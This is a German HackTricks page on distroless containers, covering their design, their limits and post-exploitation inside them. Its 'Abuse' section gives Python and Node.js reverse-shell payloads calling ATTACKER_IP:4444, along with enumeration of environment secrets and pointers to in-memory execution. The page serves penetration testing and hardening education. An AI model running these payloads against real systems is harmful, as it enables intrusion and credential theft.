# <span class="translation-source-anchor" id="distroless-containers"></span>Distroless-Container

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Überblick

Ein **distroless** -Container-Image enthält die **minimal erforderlichen Laufzeitkomponenten zum Ausführen einer bestimmten Anwendung** und entfernt absichtlich übliche Distribution-Tools wie Paketmanager, Shells und große Sammlungen allgemeiner Benutzerland-Dienstprogramme. In der Praxis enthalten distroless-Images oft nur die Anwendungsbinärdatei oder Laufzeitumgebung, die zugehörigen Shared Libraries, Zertifikatssammlungen und ein sehr kleines Dateisystemlayout. <sup>[[1]](#references)</sup>

Es geht dabei nicht darum, dass distroless ein neues Kernel-Isolationsverfahren wäre. Distroless ist eine **Strategie für das Image-Design**. Sie verändert, was **im** Dateisystem des Containers verfügbar ist, nicht die Art und Weise, wie der Kernel den Container isoliert. Dieser Unterschied ist wichtig, denn distroless härtet die Umgebung vor allem dadurch, dass es einschränkt, was ein Angreifer nach der Ausführung von Code nutzen kann. Es ersetzt keine Namespaces, seccomp, Capabilities, AppArmor, SELinux oder andere Laufzeit-Isolationsmechanismen.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Warum es Distroless gibt

Distroless-Images werden hauptsächlich eingesetzt, um Folgendes zu reduzieren:

- die Imagegröße
- die betriebliche Komplexität des Images
- die Anzahl der Pakete und Binärdateien, die Schwachstellen enthalten könnten
- die Anzahl der standardmäßig verfügbaren Tools, die ein Angreifer nach einem erfolgreichen Angriff nutzen kann

Deshalb sind distroless-Images bei der Bereitstellung von Produktionsanwendungen beliebt. Ein Container ohne Shell, Paketmanager und nahezu ohne allgemeine Tools lässt sich im Betrieb in der Regel leichter einschätzen und nach einer Kompromittierung schwerer interaktiv missbrauchen.

Zu den bekannten Image-Familien im distroless-Stil gehören:

- Googles distroless-Images <sup>[[1]](#references)</sup>
- Gehärtete/minimale Images von Chainguard <sup>[[2]](#references)</sup>

Prüfen Sie beim Überprüfen, ob ein Workload über eine Shell verfügt, das genaue Image-Tag. [Googles Distroless-Debug-Images](https://github.com/GoogleContainerTools/distroless#debug-images), einschließlich der Varianten `:debug` und `:debug-nonroot`, enthalten eine BusyBox-Shell. Verwenden Sie diese Varianten zur Fehlerbehebung und wählen Sie für Produktions-Workloads, die ohne Shell ausgeführt werden sollen, das entsprechende Image ohne Debug-Funktionen.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Was Distroless nicht bedeutet

Ein distroless-Container ist **nicht**:

- automatisch rootless
- automatisch nicht privilegiert
- automatisch schreibgeschützt
- automatisch durch seccomp, AppArmor oder SELinux geschützt
- automatisch vor einem Ausbruch aus dem Container geschützt

Es ist weiterhin möglich, ein Distroless-Image mit `--privileged`, gemeinsam genutzten Host-Namespaces, gefährlichen Bind-Mounts oder einem eingebundenen Runtime-Socket auszuführen. In diesem Szenario ist das Image möglicherweise minimal, der Container kann aber dennoch katastrophal unsicher sein. Distroless verändert die **Angriffsfläche im Userland**, nicht die **Kernel-Vertrauensgrenze**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Typische Betriebsmerkmale

Wenn du einen Distroless-Container kompromittierst, fällt dir meist als Erstes auf, dass gängige Annahmen nicht mehr zutreffen. Möglicherweise gibt es kein `sh`, kein `bash`, kein `ls`, kein `id`, kein `cat` und manchmal nicht einmal eine libc-basierte Umgebung, die sich so verhält, wie es deine üblichen Methoden erwarten lassen. Das betrifft sowohl Angriff als auch Verteidigung, denn fehlende Werkzeuge verändern Debugging, Incident Response und Post-Exploitation.

Die häufigsten Muster sind:

- Die Anwendungs-Runtime ist vorhanden, aber sonst kaum etwas.
- Shell-basierte Payloads schlagen fehl, weil keine Shell vorhanden ist.
- Gängige Einzeiler zur Aufklärung schlagen fehl, weil die Hilfsprogramme fehlen.
- Dateisystemschutzmaßnahmen wie ein schreibgeschütztes Root-Dateisystem oder `noexec` an beschreibbaren tmpfs-Speicherorten sind häufig ebenfalls vorhanden.

Diese Kombination führt meist dazu, dass von „Distroless weaponisieren“ die Rede ist.

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless und Post-Exploitation

Die größte offensive Herausforderung in einer Distroless-Umgebung ist nicht immer die erste RCE. Oft kommt es darauf an, was danach geschieht. Wenn der kompromittierte Workload Codeausführung in einer Sprach-Runtime wie Python, Node.js, Java oder Go ermöglicht, kannst du möglicherweise beliebige Logik ausführen, allerdings nicht über die normalen, Shell-zentrierten Arbeitsabläufe, die bei anderen Linux-Zielen üblich sind.

Das bedeutet, dass sich die Post-Exploitation häufig in eine von drei Richtungen verlagert:

1. **Die vorhandene Sprach-Runtime direkt verwenden** , um die Umgebung zu untersuchen, Sockets zu öffnen, Dateien zu lesen oder zusätzliche Payloads bereitzustellen.
2. **Eigene Werkzeuge in den Speicher laden** , wenn das Dateisystem schreibgeschützt ist oder beschreibbare Speicherorte mit `noexec` eingebunden sind.
3. **Vorhandene Binärdateien im Image missbrauchen** , wenn die Anwendung oder ihre Abhängigkeiten etwas unerwartet Nützliches enthalten.

## <span class="translation-source-anchor" id="abuse"></span>Missbrauch

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Enumerieren Sie die bereits vorhandene Laufzeitumgebung

In vielen Distroless-Containern gibt es keine Shell, aber eine Anwendungs-Laufzeitumgebung ist dennoch vorhanden. Wenn das Ziel ein Python-Dienst ist, ist Python vorhanden. Wenn das Ziel Node.js ist, ist Node vorhanden. Das bietet oft genügend Möglichkeiten, Dateien aufzulisten, Umgebungsvariablen auszulesen, Reverse-Shells zu öffnen und die Ausführung im Arbeitsspeicher vorzubereiten, ohne jemals `/bin/sh` aufzurufen.

Ein einfaches Beispiel mit Python:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Ein einfaches Beispiel mit Node.js:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- Auslesen von Umgebungsvariablen, oft einschließlich Zugangsdaten oder Dienstendpunkten
- Auflisten des Dateisystems ohne `/bin/ls`
- Ermitteln beschreibbarer Pfade und eingebundener Geheimnisse

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Interaktive Laufzeitumgebung ohne `/bin/sh`

Wenn das Image weder `sh` noch `bash` enthält, schlägt eine klassische Reverse-Shell auf Shell-Basis fehl. In diesem Fall lässt sich stattdessen eine interaktive Sitzung in der installierten Programmiersprachen-Laufzeitumgebung bereitstellen, anstatt eine nicht vorhandene Shell zu starten.

Beispielsweise leitet diese Python-Nutzlast eine interaktive Python-Konsole über einen Socket um:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

Mit dem entsprechenden Ansatz in Node.js lässt sich über einen Socket empfangenes JavaScript auswerten. Es handelt sich um eine JavaScript-REPL, nicht um eine Betriebssystem-Shell; Datei-, Prozess- und Netzwerkoperationen müssen über die APIs von Node ausgeführt werden:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Beide Beispiele setzen eine ausgehende Netzwerkverbindung und einen verfügbaren Interpreter voraus und bieten nur die Funktionen, die dieser Interpreter bereitstellt.

Falls das Image unerwarteterweise `/bin/sh` enthält, sind die klassischen, durch einen Interpreter unterstützten Shell-Nutzlasten weiterhin nützlich. Sie werden separat aufgeführt, da sie nicht wirklich ohne Shell auskommen:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

Das ältere Python-Muster mit einer Befehlsschleife ist ebenfalls nützlich, wenn `/bin/sh` vorhanden ist, ein interaktives PTY jedoch unpraktisch ist. Es wird hier beibehalten, wobei die tatsächliche Abhängigkeit ausdrücklich genannt wird: `subprocess.run(..., shell=True)` ruft die System-Shell auf und ist daher **keine** Technik, die ohne Shell auskommt.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Vollständiges Beispiel: Python-Befehlsschleife ohne Shell

Wenn das Image Python, aber überhaupt keine Shell enthält, kann eine lokale Python-REPL weiterhin die Untersuchung des Dateisystems, der Umgebung und des Netzwerks ermöglichen:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Diese Schleife ruft `/bin/sh` nicht auf. Sie wertet Python-Ausdrücke und -Anweisungen direkt aus. Daher müssen Python-APIs statt Shell-Befehlen verwendet werden. Innerhalb dieser Einschränkung kann sie dennoch einen großen Teil der Möglichkeiten einer einfachen Shell bieten: das Auflisten von Dateien und Umgebungsvariablen, den Datenzugriff, Netzwerkaktivitäten und das Bereitstellen weiterer Nutzlasten über die installierte Laufzeitumgebung.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Werkzeugausführung im Arbeitsspeicher

Distroless-Images werden oft kombiniert mit:

- `readOnlyRootFilesystem: true`
- beschreibbarem, aber mit `noexec` eingehängtem tmpfs wie `/dev/shm`
- fehlenden Paketverwaltungswerkzeugen

Diese Kombination macht klassische Workflows nach dem Muster „Binärdatei herunterladen, auf der Festplatte speichern und ausführen“ unzuverlässig. In solchen Fällen sind Techniken zur Ausführung im Arbeitsspeicher die wichtigste Lösung.

Die entsprechende Seite findest du hier:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Die relevantesten Techniken dort sind:

- `memfd_create` + `execve` über Skriptlaufzeitumgebungen <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Bei einem Python-, Node.js- oder PHP-Dienst kann der Einstiegspunkt eine Anwendungsschwachstelle sein, etwa eine Template-Injection, Prototype Pollution oder unsichere Auswertung. Führt sie zur Codeausführung innerhalb des Prozesses, kann eine Technik mit `/proc/self/mem` einen Loader ohne Shell oder ausführbare Datei auf der Festplatte starten. Die Ausführung erfolgt weiterhin unter der Identität des Containerprozesses; für einen Ausbruch aus dem Container ist eine separate Schwachstelle in der Laufzeitumgebung oder an der Host-Grenze erforderlich. Die Voraussetzungen findest du unter [Techniken für schreibgeschützte/noexec/distroless-Umgebungen](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md).

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Bereits im Image vorhandene Binärdateien

Manche Distroless-Images enthalten weiterhin betrieblich notwendige Binärdateien, die nach einer Kompromittierung nützlich werden können. Ein wiederholt beobachtetes Beispiel ist `openssl`, da Anwendungen es manchmal für kryptografische Aufgaben oder TLS-bezogene Vorgänge benötigen.

Ein schnelles Suchmuster ist:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Ist `openssl` vorhanden, lässt es sich möglicherweise für Folgendes nutzen:

- ausgehende TLS-Verbindungen
- Datenexfiltration über einen zulässigen ausgehenden Kanal
- Zwischenspeicherung von Payload-Daten in codierten/verschlüsselten Blobs

Der konkrete Missbrauch hängt davon ab, was tatsächlich installiert ist. Die allgemeine Idee ist jedoch, dass Distroless nicht „überhaupt keine Tools“ bedeutet, sondern „deutlich weniger Tools als ein normales Distributions-Image“.

## <span class="translation-source-anchor" id="checks"></span>Prüfungen

Mit diesen Prüfungen soll festgestellt werden, ob das Image in der Praxis tatsächlich Distroless ist und welche Laufzeit- oder Hilfsprogramme für Aktivitäten nach der Kompromittierung noch verfügbar sind.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Das ist hier interessant:

- Gibt es keine Shell, aber eine Laufzeitumgebung wie Python oder Node, sollten Aktivitäten nach der Kompromittierung auf laufzeitgesteuerte Ausführung umgestellt werden.
- Ist das Root-Dateisystem schreibgeschützt und `/dev/shm` beschreibbar, aber mit `noexec` eingebunden, werden Techniken zur Ausführung im Arbeitsspeicher deutlich relevanter.
- Wenn Hilfsprogramme wie `openssl`, `busybox` oder `java` vorhanden sind, bieten sie möglicherweise genügend Funktionen, um weiteren Zugriff zu ermöglichen.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Standardwerte der Laufzeitumgebung

| Image- / Plattformstil | Standardzustand | Typisches Verhalten | Häufige manuelle Abschwächungen |
| --- | --- | --- | --- |
| Images im Google-Distroless-Stil | Von Grund auf minimales Userland | Keine Shell, kein Paketmanager, nur Abhängigkeiten der Anwendung bzw. Laufzeitumgebung | Debugging-Ebenen und Shells als Sidecars hinzufügen, busybox oder andere Tools hineinkopieren |
| Minimale Images von Chainguard | Von Grund auf minimales Userland | Reduzierte Paketoberfläche, oft auf eine Laufzeitumgebung oder einen Dienst ausgerichtet | `:latest-dev` oder Debug-Varianten verwenden, Tools während des Builds hineinkopieren |
| Kubernetes-Workloads mit Distroless-Images | Hängt von der Pod-Konfiguration ab | Distroless betrifft nur das Userland; die Sicherheitslage des Pods hängt weiterhin von der Pod-Spezifikation und den Laufzeitvorgaben ab | Ephemere Debug-Container, Host-Einhängungen und privilegierte Pod-Einstellungen hinzufügen |
| Docker / Podman mit Distroless-Images | Hängt von den Ausführungs-Flags ab | Minimales Dateisystem, aber die Laufzeitsicherheit hängt weiterhin von Flags und der Daemon-Konfiguration ab | `--privileged`, gemeinsam genutzte Host-Namespaces, Laufzeit-Socket-Einhängungen, beschreibbare Host-Bind-Mounts |

Entscheidend ist: Distroless ist eine **Image-Eigenschaft**, kein Laufzeitschutz. Sein Nutzen besteht darin, die nach einer Kompromittierung im Dateisystem verfügbaren Komponenten zu reduzieren. Multi-Stage-Builds sind eine gängige Methode, um Build-Tools aus dem finalen Image herauszuhalten. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Verwandte Seiten

Für Umgehungen von Dateisystem- und Speicherausführung, die in Distroless-Umgebungen häufig benötigt werden:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Für den Missbrauch von Container-Runtimes, Sockets und Mounts, der auch für Distroless-Workloads relevant ist:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [GoogleContainerTools – Distroless-Container-Images](https://github.com/GoogleContainerTools/distroless)
- [2] [Dokumentation zu Chainguard Images](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` – Linux-Handbuchseite](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
